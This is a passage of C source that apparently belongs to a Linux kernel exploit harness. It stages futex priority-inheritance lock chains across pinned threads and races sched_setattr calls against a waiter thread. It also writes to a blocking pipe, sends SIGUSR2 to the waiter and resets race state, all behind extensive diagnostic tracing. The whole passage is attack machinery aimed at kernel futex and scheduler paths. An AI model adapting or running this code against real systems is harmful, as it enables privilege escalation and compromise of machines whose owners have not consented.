#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint_text(
        "pi-post-cleanup-target-unlock-skipped", tid,
        (unsigned long long)waiter_futex_ret,
        "positive_requeue_success_required=1");
#endif
  }
#endif
  atomic_store(&route_done, 1);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("waiter-route-done", tid, 0, 1, 0);
#endif

#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
  errno = 0;
  long chain_unlock_ret =
      futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  int chain_unlock_errno = chain_unlock_ret < 0 ? errno : 0;
#else
  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
#endif
  while (!atomic_load(&owner_chain_done)) {
    usleep(1000);
  }
#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
  int post_cleanup_probe_ready =
      waiter_futex_ret == 0 && target_release_needed &&
      post_cleanup_target_unlock_ok && chain_unlock_ret == 0 &&
      chain_unlock_errno == 0 &&
      atomic_load_explicit(&owner_chain_done, memory_order_acquire);
  if (post_cleanup_probe_ready) {
    pr_info("RMG_PI_POST_CLEANUP_SCHED_PROBE_READY tid=%d wait=%ld/%d "
            "target_unlock=1 chain_unlock=%ld/%d owner_chain_done=1\n",
            tid, waiter_futex_ret, waiter_futex_errno, chain_unlock_ret,
            chain_unlock_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint_text(
        "pi-post-cleanup-sched-probe-ready", tid,
        (unsigned long long)waiter_futex_ret,
        "target_unlock_ret=0,chain_unlock_ret=0,owner_chain_done=1");
#endif
    atomic_store_explicit(&rmg_diag_pi_post_cleanup_probe_state, 1,
                          memory_order_release);
    while (!atomic_load_explicit(&rmg_diag_pi_post_cleanup_probe_release,
                                 memory_order_acquire))
      usleep(1000);
  } else {
    pr_info("RMG_PI_POST_CLEANUP_SCHED_PROBE_READY tid=%d pass=0 "
            "wait=%ld/%d target_unlock=%d chain_unlock=%ld/%d "
            "owner_chain_done=%d\n",
            tid, waiter_futex_ret, waiter_futex_errno,
            post_cleanup_target_unlock_ok, chain_unlock_ret,
            chain_unlock_errno,
            atomic_load_explicit(&owner_chain_done, memory_order_acquire));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint_text(
        "pi-post-cleanup-sched-probe-ineligible", tid,
        (unsigned long long)waiter_futex_ret,
        "cleanup_preconditions_failed=1");
#endif
    atomic_store_explicit(&rmg_diag_pi_post_cleanup_probe_state, 2,
                          memory_order_release);
  }
#endif
  return NULL;
}

#if defined(RMG_DIAG_COW_CONSUMER_AFFINITY) && \
    RMG_DIAG_COW_CONSUMER_AFFINITY && !RMG_DIAG_STRICT_ROLE_PLACEMENT
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    ((!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
     (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
      !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
      !RMG_DIAG_UCLAMP_TRIGGER_ONLY))
#error "consumer affinity diagnostic requires COW-only or guarded PI mode with passive COW tracing"
#endif
static unsigned long long rmg_diag_consumer_affinity_mask64(
    const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static void rmg_diag_log_consumer_affinity(const char *phase,
                                           int requested, int avoid) {
  cpu_set_t mask;
  CPU_ZERO(&mask);
  errno = 0;
  int ret = sched_getaffinity(0, sizeof(mask), &mask);
  int saved_errno = ret == 0 ? 0 : errno;
  pr_info("COW_CONSUMER_AFFINITY phase=%s tid=%ld requested=%d avoid=%d "
          "sched_cpu=%d getaffinity=%d errno=%d mask=%016llx\n",
          phase, (long)syscall(SYS_gettid), requested, avoid, sched_getcpu(),
          ret, saved_errno,
          ret == 0 ? rmg_diag_consumer_affinity_mask64(&mask) : 0);
}

static int rmg_diag_pin_consumer_with_allowed_affinity(size_t requested,
                                                        int avoid) {
  int requested_core = (int)requested;
  rmg_diag_log_consumer_affinity("before-widen", requested_core, avoid);

  cpu_set_t all_cpus;
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  pr_info("COW_CONSUMER_AFFINITY_WIDEN tid=%ld result=%d errno=%d\n",
          (long)syscall(SYS_gettid), widen_ret, widen_errno);
  rmg_diag_log_consumer_affinity("after-widen", requested_core, avoid);

#if RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE
  cpu_set_t allowed;
  CPU_ZERO(&allowed);
  errno = 0;
  int allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
  int allowed_errno = allowed_ret == 0 ? 0 : errno;
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_consumer_affinity_mask64(&allowed) : 0;
  int helper_cpu = RMG_DIAG_COW_HELPER_CPU;
  int observer_cpu = RMG_DIAG_COW_OBSERVER_CPU;
  int selected_cpu = -1;

  if (widen_ret == 0 && allowed_ret == 0) {
    /* Prefer the requested role, then the highest live CPU that does not
     * collide with the waiter, mmap helper, or passive observer. The kernel's
     * effective affinity mask already excludes isolated CPUs. */
    for (int pass = -1; pass < 64; pass++) {
      int candidate = pass < 0 ? requested_core : 63 - pass;
      if (candidate < 0 || candidate >= CPU_SETSIZE ||
          candidate == avoid || candidate == helper_cpu ||
          candidate == observer_cpu || !CPU_ISSET(candidate, &allowed))
        continue;
      selected_cpu = candidate;
      break;
    }
  }

  cpu_set_t requested_mask, effective_mask;
  CPU_ZERO(&requested_mask);
  CPU_ZERO(&effective_mask);
  int pin_ret = -1;
  int pin_errno = allowed_errno ? allowed_errno : ENODEV;
  int effective_ret = -1;
  int effective_errno = 0;
  int current_cpu = -1;
  int verified = 0;
  if (selected_cpu >= 0) {
    CPU_SET(selected_cpu, &requested_mask);
    errno = 0;
    pin_ret = sched_setaffinity(0, sizeof(requested_mask), &requested_mask);
    pin_errno = pin_ret == 0 ? 0 : errno;
    errno = 0;
    effective_ret = sched_getaffinity(0, sizeof(effective_mask),
                                      &effective_mask);
    effective_errno = effective_ret == 0 ? 0 : errno;
    current_cpu = sched_getcpu();
    int effective_count = 0;
    if (effective_ret == 0) {
      for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
        effective_count += CPU_ISSET(cpu, &effective_mask) ? 1 : 0;
    }
    verified = pin_ret == 0 && effective_ret == 0 &&
        effective_count == 1 && CPU_ISSET(selected_cpu, &effective_mask) &&
        current_cpu == selected_cpu;
    if (!verified && pin_errno == 0)
      pin_errno = effective_errno ? effective_errno : EINVAL;
  }
  atomic_store_explicit(&route_consumer_role_cpu,
                        verified ? selected_cpu : -1,
                        memory_order_release);

  pr_info("COW_CONSUMER_ROLE_SELECT requested=%d waiter=%d "
          "configured_helper=%d "
          "observer=%d allowed=%016llx selected=%d verified=%d "
          "pin=%d/%d effective=%d/%d current=%d\n",
          requested_core, avoid, helper_cpu, observer_cpu, allowed_bits,
          selected_cpu, verified, pin_ret, pin_errno, effective_ret,
          effective_errno, current_cpu);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char role_detail[192];
  snprintf(role_detail, sizeof(role_detail),
           "requested=%d,waiter=%d,configured_helper=%d,observer=%d,"
           "allowed=%016llx,"
           "selected=%d,verified=%d,pin=%d/%d,effective=%d/%d,current=%d",
           requested_core, avoid, helper_cpu, observer_cpu, allowed_bits,
           selected_cpu, verified, pin_ret, pin_errno, effective_ret,
           effective_errno, current_cpu);
  rmg_diag_checkpoint_text("cow-consumer-role-select", selected_cpu,
                           allowed_bits, role_detail);
#endif
  rmg_diag_log_consumer_affinity("after-pin", requested_core, avoid);
  pr_info("COW_CONSUMER_PIN requested=%d avoid=%d selected=%d verified=%d\n",
          requested_core, avoid, selected_cpu, verified);
  if (!verified)
    errno = pin_errno ? pin_errno : EINVAL;
  return verified;
#else
  int pinned = pin_to_core_ex(requested, avoid);
  rmg_diag_log_consumer_affinity("after-pin", requested_core, avoid);
  pr_info("COW_CONSUMER_PIN requested=%d avoid=%d selected=%d\n",
          requested_core, avoid, pinned);
  return pinned;
#endif
}
#endif

/* owner_thread for the waiter32 path: uses shared-memory futex words. */
void *owner_thread_w32(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(w32_f_pi_target, FUTEX_LOCK_PI, 0, NULL,
                              NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }

  /* Tell waiter32 that the owner holds f_pi_target */
  w32_w32(W32_SHM_OWNER_STARTED, 1);
  atomic_store(&owner_started, 1);

  /* Lock the chain -- blocks until waiter32 unlocks it after futex return */
  futex_op(w32_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  w32_w32(W32_SHM_OWNER_CHAIN, 1);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  int tid = (int)syscall(SYS_gettid);
  atomic_store_explicit(&pi_owner_tid, tid, memory_order_release);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-owner-thread", tid, 0,
                           "target=owner-chain,op=FUTEX_LOCK_PI");
#endif
  pr_info("pi-owner thread tid=%d target=owner-chain\n", tid);

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
  atomic_store_explicit(&rmg_diag_pi_target_lock_acquired,
                        lock_target == 0, memory_order_release);
#endif

  while (!atomic_load(&waiter_ready)) {
    usleep(1000);
  }

#if RMG_DIAG_PI_OWNER_NICE1 && !RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP
  errno = 0;
  rmg_diag_pi_owner_scheduler_snapshot("before-nice1", tid);
  errno = 0;
  int owner_nice_set_ret = setpriority(PRIO_PROCESS, tid, 1);
  int owner_nice_set_errno = owner_nice_set_ret == 0 ? 0 : errno;
  errno = 0;
  int owner_nice_readback = getpriority(PRIO_PROCESS, tid);
  int owner_nice_readback_errno = errno;
  rmg_diag_pi_owner_scheduler_snapshot("after-nice1", tid);
  int owner_nice_ok = owner_nice_set_ret == 0 &&
                      owner_nice_set_errno == 0 &&
                      owner_nice_readback_errno == 0 &&
                      owner_nice_readback == 1;
  pr_info("RMG_PI_OWNER_NICE1 tid=%d set_ret=%d set_errno=%d "
          "readback=%d readback_errno=%d pass=%d\n",
          tid, owner_nice_set_ret, owner_nice_set_errno,
          owner_nice_readback, owner_nice_readback_errno, owner_nice_ok);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  char owner_nice_detail[160];
  snprintf(owner_nice_detail, sizeof(owner_nice_detail),
           "set_ret=%d,set_errno=%d,readback=%d,readback_errno=%d,pass=%d",
           owner_nice_set_ret, owner_nice_set_errno,
           owner_nice_readback, owner_nice_readback_errno, owner_nice_ok);
  rmg_diag_checkpoint_text("pi-owner-nice1", tid,
                           (unsigned long long)owner_nice_readback,
                           owner_nice_detail);
#endif
  atomic_store_explicit(&rmg_diag_pi_owner_nice_ready, owner_nice_ok,
                        memory_order_release);
#endif

  atomic_store(&owner_started, 1);
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
  while (!atomic_load_explicit(&rmg_diag_pi_release_decision_ready,
                               memory_order_acquire)) {
    usleep(1000);
  }

  int target_release_needed = atomic_load_explicit(
      &rmg_diag_pi_target_release_needed, memory_order_acquire);
  int target_lock_acquired = atomic_load_explicit(
      &rmg_diag_pi_target_lock_acquired, memory_order_acquire);
  if (target_release_needed && target_lock_acquired) {
    errno = 0;
    long target_unlock_ret =
        futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    int target_unlock_errno = target_unlock_ret < 0 ? errno : 0;
    pr_info("RMG_PI_TARGET_RELEASE tid=%d needed=1 held=1 ret=%ld errno=%d\n",
            tid, target_unlock_ret, target_unlock_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char target_release_detail[128];
    snprintf(target_release_detail, sizeof(target_release_detail),
             "needed=1,held=1,ret=%ld,errno=%d", target_unlock_ret,
             target_unlock_errno);
    rmg_diag_checkpoint_text("pi-target-release", tid,
                             (unsigned long long)target_unlock_ret,
                             target_release_detail);
#endif
  } else {
    pr_info("RMG_PI_TARGET_RELEASE tid=%d needed=%d held=%d ret=skipped\n",
            tid, target_release_needed, target_lock_acquired);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    char target_release_detail[128];
    snprintf(target_release_detail, sizeof(target_release_detail),
             "needed=%d,held=%d,ret=skipped", target_release_needed,
             target_lock_acquired);
    rmg_diag_checkpoint_text(
        "pi-target-release", tid, (unsigned long long)target_release_needed,
        target_release_detail);
#endif
  }
#endif
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  int owner_tid = (int)syscall(SYS_gettid);
#if RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK
  pr_info("pi-futex call=owner-chain phase=skip tid=%d uaddr=%p\n",
          owner_tid, (void *)&f_pi_chain);
#else
  pr_info("pi-futex call=owner-chain phase=enter tid=%d uaddr=%p\n",
          owner_tid, (void *)&f_pi_chain);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  cpu_set_t owner_affinity;
  CPU_ZERO(&owner_affinity);
  errno = 0;
  int owner_affinity_ret =
      sched_getaffinity(0, sizeof(owner_affinity), &owner_affinity);
  int owner_affinity_errno = owner_affinity_ret == 0 ? 0 : errno;
  unsigned long long owner_affinity_mask = 0;
  if (owner_affinity_ret == 0) {
    for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &owner_affinity))
        owner_affinity_mask |= 1ULL << cpu;
    }
  }
  errno = 0;
  int owner_current_cpu = sched_getcpu();
  int owner_cpu_errno = owner_current_cpu < 0 ? errno : 0;
  int owner_expected_waiter_cpu = atomic_load(&route_waiter_core);
  char owner_context[192];
#if RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK
  snprintf(owner_context, sizeof(owner_context),
           "call=owner-chain,op=FUTEX_LOCK_PI,phase=skipped,cpu=%d,"
           "cpu_errno=%d,affinity=%d/%d,mask=%016llx,waiter_cpu=%d",
           owner_current_cpu, owner_cpu_errno, owner_affinity_ret,
           owner_affinity_errno, owner_affinity_mask,
           owner_expected_waiter_cpu);
  rmg_diag_checkpoint_text(
      "pi-futex-owner-skip-context", owner_tid,
      (unsigned long long)(uintptr_t)&f_pi_chain,
      owner_context);
#else
  snprintf(owner_context, sizeof(owner_context),
           "call=owner-chain,op=FUTEX_LOCK_PI,phase=enter,cpu=%d,"
           "cpu_errno=%d,affinity=%d/%d,mask=%016llx,waiter_cpu=%d",
           owner_current_cpu, owner_cpu_errno, owner_affinity_ret,
           owner_affinity_errno, owner_affinity_mask,
           owner_expected_waiter_cpu);
  rmg_diag_checkpoint_text(
      "pi-futex-owner-enter", owner_tid,
      (unsigned long long)(uintptr_t)&f_pi_chain,
      owner_context);
#endif
#endif
#endif

#if RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK
  pr_warning("diagnostic skip-owner-chain is active; FUTEX_LOCK_PI on "
             "f_pi_chain is not issued\n");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text(
      "pi-owner-chain-lock-skipped", owner_tid,
      (unsigned long long)(uintptr_t)&f_pi_chain,
      "call=owner-chain,op=FUTEX_LOCK_PI,issued=0");
#endif
#else
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  errno = 0;
  long chain_ret = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  int chain_errno = errno;
  pr_info("pi-futex call=owner-chain phase=exit tid=%d uaddr=%p "
          "ret=%ld errno=%d\n",
          owner_tid, (void *)&f_pi_chain, chain_ret, chain_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-futex-owner-return", owner_tid,
                           (unsigned long long)(uintptr_t)&f_pi_chain,
                           "call=owner-chain,phase=return");
#endif
#else
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
#endif
#endif
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
    (defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
     RMG_DIAG_COW_CONSUMER_STATE_TRACE) || \
    RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  atomic_store_explicit(&route_consumer_tid, (int)syscall(SYS_gettid),
                        memory_order_release);
#endif
  int requested_consumer_cpu = RMG_DIAG_CONSUMER_CORE;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
  requested_consumer_cpu = rmg_diag_pi_consumer_cpu();
  if (requested_consumer_cpu < 0 || requested_consumer_cpu >= CPU_SETSIZE) {
    pr_warning("RMG_PI_ROUTE_CONSUMER_PIN no-selected-role=%d stop=1\n",
               requested_consumer_cpu);
    atomic_store(&route_consumer_pin_errno, EINVAL);
    atomic_store_explicit(&route_consumer_pin_ready, 1,
                          memory_order_release);
    rmg_diag_record_placement_error(EINVAL);
    return NULL;
  }
#endif
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  requested_consumer_cpu = rmg_diag_pi_consumer_cpu();
  while (!atomic_load_explicit(&route_waiter_pin_ready,
                               memory_order_acquire)) {
    usleep(1000);
  }
  int waiter_pin_errno = atomic_load(&route_waiter_pin_errno);
  if (waiter_pin_errno != 0) {
    atomic_store(&route_consumer_pin_errno, waiter_pin_errno);
    atomic_store_explicit(&route_consumer_pin_ready, 1,
                          memory_order_release);
    rmg_diag_record_placement_error(waiter_pin_errno);
    return NULL;
  }
  int pin_ok = rmg_diag_widen_and_pin_exact_cpu(
      requested_consumer_cpu, "consumer");
  int pin_errno = pin_ok ? 0 : (errno ? errno : EINVAL);
  atomic_store(&route_consumer_pin_errno, pin_errno);
  if (!pin_ok) {
    atomic_store_explicit(&route_consumer_pin_ready, 1,
                          memory_order_release);
    rmg_diag_record_placement_error(pin_errno);
    return NULL;
  }
#elif defined(RMG_DIAG_COW_CONSUMER_AFFINITY) && \
    RMG_DIAG_COW_CONSUMER_AFFINITY
  /* waiter_thread is created immediately before this thread. Wait until it
   * publishes its actual pinned CPU so the fallback cannot collide with it. */
  while (!atomic_load_explicit(&waiter_ready, memory_order_acquire)) {
    usleep(1000);
  }
  int waiter_core = atomic_load_explicit(&route_waiter_core,
                                         memory_order_acquire);
  rmg_diag_pin_consumer_with_allowed_affinity(
      requested_consumer_cpu, waiter_core);
#else
  pin_to_core_ex(requested_consumer_cpu,
                 atomic_load(&route_waiter_core));
#endif
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
  cpu_set_t consumer_effective;
  CPU_ZERO(&consumer_effective);
  errno = 0;
  int consumer_affinity_ret = sched_getaffinity(
      0, sizeof(consumer_effective), &consumer_effective);
  int consumer_affinity_errno = consumer_affinity_ret == 0 ? 0 : errno;
  unsigned long long consumer_affinity_bits = consumer_affinity_ret == 0
      ? rmg_diag_strict_affinity_mask64(&consumer_effective) : 0;
  int consumer_affinity_count = 0;
  int selected_consumer_cpu = -1;
  if (consumer_affinity_ret == 0) {
    for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &consumer_effective)) {
        consumer_affinity_count++;
        selected_consumer_cpu = cpu;
      }
    }
  }
  errno = 0;
  int consumer_current_cpu = sched_getcpu();
  int consumer_current_errno = consumer_current_cpu >= 0 ? 0 : errno;
  int consumer_pin_errno = consumer_affinity_ret != 0
      ? (consumer_affinity_errno ? consumer_affinity_errno : EIO)
      : consumer_affinity_count != 1 ||
            consumer_current_cpu != selected_consumer_cpu
          ? EINVAL : 0;
  atomic_store_explicit(&route_consumer_requested_cpu,
                        requested_consumer_cpu, memory_order_release);
  atomic_store_explicit(&route_consumer_selected_cpu,
                        consumer_affinity_count == 1
                            ? selected_consumer_cpu : -1,
                        memory_order_release);
  atomic_store_explicit(&route_consumer_current_cpu, consumer_current_cpu,
                        memory_order_release);
  atomic_store_explicit(&route_consumer_affinity_mask,
                        consumer_affinity_bits, memory_order_release);
  atomic_store_explicit(&route_consumer_pin_errno, consumer_pin_errno,
                        memory_order_release);
  atomic_store_explicit(&route_consumer_pin_ready, 1, memory_order_release);
  pr_info("RMG_PI_ROUTE_CONSUMER_PIN tid=%d requested=%d selected=%d "
          "affinity_ret=%d errno=%d mask=%016llx count=%d "
          "current=%d current_errno=%d ready=1 pin_errno=%d\n",
          (int)syscall(SYS_gettid), requested_consumer_cpu,
          consumer_affinity_count == 1 ? selected_consumer_cpu : -1,
          consumer_affinity_ret, consumer_affinity_errno,
          consumer_affinity_bits, consumer_affinity_count,
          consumer_current_cpu, consumer_current_errno, consumer_pin_errno);
#endif
#if RMG_DIAG_STRICT_ROLE_PLACEMENT && !RMG_DIAG_PI_PRE_CMP_MASK_GATE
  /* The controller waits for this publication after the consumer's exact
   * pin succeeds. The optional pre-CMP mask gate publishes it later when
   * enabled; without that gate, publish readiness here. */
  atomic_store_explicit(&route_consumer_pin_ready, 1, memory_order_release);
#endif
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  rmg_diag_thread_affinity_snapshot("route_consumer_ready", 0,
                                    RMG_DIAG_CONSUMER_CORE, -1, 0);
#endif
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("consumer-start", (int)syscall(SYS_gettid),
                              0, 0, 0);
#endif

#if defined(RMG_DIAG_COW_NO_SCHED_SETATTR) && \
    RMG_DIAG_COW_NO_SCHED_SETATTR
  pr_info("consumer baseline self-sched_setattr skipped by COW-only guard\n");
#else
  {
    int self = (int)syscall(SYS_gettid);
    struct timespec b0;
    clock_gettime(CLOCK_MONOTONIC, &b0);
    (void)sched_setattr_tid_nochange(self);
    struct timespec b1;
    clock_gettime(CLOCK_MONOTONIC, &b1);
    long long base_us = (long long)(b1.tv_sec - b0.tv_sec) * 1000000LL +
                        (b1.tv_nsec - b0.tv_nsec) / 1000LL;
    pr_info("consumer baseline self-sched_setattr us=%lld\n", base_us);
  }
#endif

  int seen = 0;

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
#if defined(RMG_DIAG_COW_NO_SCHED_SETATTR) && \
    RMG_DIAG_COW_NO_SCHED_SETATTR
        pr_info("consumer sched_setattr suppressed by COW-only guard\n");
        atomic_store(&punch_consume_go, 0);
        break;
#else
        atomic_fetch_add(&consumer_calls, 1);
        errno = 0;
        int nice = atomic_load(&consumer_nice_val) + 7;
        if (nice > 19) nice = 19;
        atomic_store(&consumer_nice_val, nice);
        struct timespec t0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long sched_ret = sched_setattr_tid(tid, nice);
        int sched_errno = errno;
        struct timespec t1;
        clock_gettime(CLOCK_MONOTONIC, &t1);
        long long walk_us = (long long)(t1.tv_sec - t0.tv_sec) * 1000000LL +
                            (t1.tv_nsec - t0.tv_nsec) / 1000LL;
        if (walk_us < 0) {
          walk_us = 0;
        }
        if (walk_us > 1000000LL) {
          walk_us = 1000000LL;
        }
        atomic_store(&consumer_walk_us, (int)walk_us);
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        } else {
          pr_warning("consumer sched_setattr ret=%ld errno=%d tid=%d\n",
                     sched_ret, sched_errno, tid);
        }
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          extern int overlay_block_pipe[2];
          if (overlay_block_pipe[1] >= 0) {
            char c = 'X';
            syscall(SYS_write, overlay_block_pipe[1], &c, 1);
          }
          if (!getenv("READINESS_PAUSE")) {
            usleep(50000);
            syscall(SYS_tgkill, getpid(), tid, SIGUSR2);
          }
          break;
        }
#endif
      }
    }
  }

#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  rmg_diag_pi_lifecycle_event("consumer-exit", (int)syscall(SYS_gettid),
                              0, 0, 0);
#endif
  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  f_pi_sanitize = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&route_waiter_pin_ready, 0);
  atomic_store(&route_waiter_pin_errno, 0);
  atomic_store(&route_consumer_pin_ready, 0);
  atomic_store(&route_consumer_pin_errno, 0);
  atomic_store(&route_consumer_tid, 0);
  atomic_store(&route_consumer_requested_cpu, -1);
  atomic_store(&route_consumer_selected_cpu, -1);
  atomic_store(&route_consumer_current_cpu, -1);
  atomic_store(&route_consumer_affinity_mask, 0);
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
  atomic_store_explicit(&route_consumer_role_cpu, -1,
                        memory_order_release);
#endif
  atomic_store(&route_placement_error, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&sanitize_ready, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
  atomic_store(&rmg_diag_pi_target_lock_acquired, 0);
  atomic_store(&rmg_diag_pi_target_release_needed, 0);
  atomic_store(&rmg_diag_pi_release_decision_ready, 0);
#endif
#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
  atomic_store(&rmg_diag_pi_post_cleanup_probe_state, 0);
  atomic_store(&rmg_diag_pi_post_cleanup_probe_release, 0);
#endif
#if RMG_DIAG_PI_OWNER_NICE1
  atomic_store(&rmg_diag_pi_owner_nice_ready, 0);
#endif
#if RMG_DIAG_PI_ABORT_ON_EDEADLK
  atomic_store(&route_pi_cycle_abort, 0);
#endif
  atomic_store(&route_done, 0);
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE
  atomic_store(&route_pre_cmp_abort, 0);
#endif
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  atomic_store(&consumer_nice_val, 0);
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
  atomic_store(&rmg_diag_pi_lifecycle_handler_enter_us, 0);
  atomic_store(&rmg_diag_pi_lifecycle_handler_exit_us, 0);
#endif
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

#if RMG_DIAG_PI_CMP_CYCLE_TRACE
static int rmg_diag_pi_read_task_text(int tid, const char *leaf, char *out,
                                      size_t out_size) {
  if (out_size == 0)
    return EINVAL;
  out[0] = '\0';
  if (tid <= 0)
    return ESRCH;

  char path[96];
  int path_len = snprintf(path, sizeof(path), "/proc/self/task/%d/%s",
                          tid, leaf);
  if (path_len < 0 || (size_t)path_len >= sizeof(path))
    return EOVERFLOW;

  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    int saved_errno = errno ? errno : EIO;
    snprintf(out, out_size, "<open:%d>", saved_errno);
    return saved_errno;
  }

  ssize_t len = read(fd, out, out_size - 1);
  int saved_errno = len < 0 ? (errno ? errno : EIO) : 0;
  close(fd);
  if (len < 0) {
    snprintf(out, out_size, "<read:%d>", saved_errno);
    return saved_errno;
  }
  out[len] = '\0';
  for (ssize_t i = 0; i < len; i++) {
    if (out[i] == '\n' || out[i] == '\r')
      out[i] = ' ';
  }
  return 0;
}

static void rmg_diag_pi_cmp_cycle_snapshot(const char *phase, long cmp_ret,
                                           int cmp_errno) {
  int waiter = atomic_load_explicit(&waiter_tid, memory_order_acquire);
  int owner = atomic_load_explicit(&pi_owner_tid, memory_order_acquire);
  int self = (int)syscall(SYS_gettid);
  char waiter_syscall[144];
  char waiter_wchan[96];
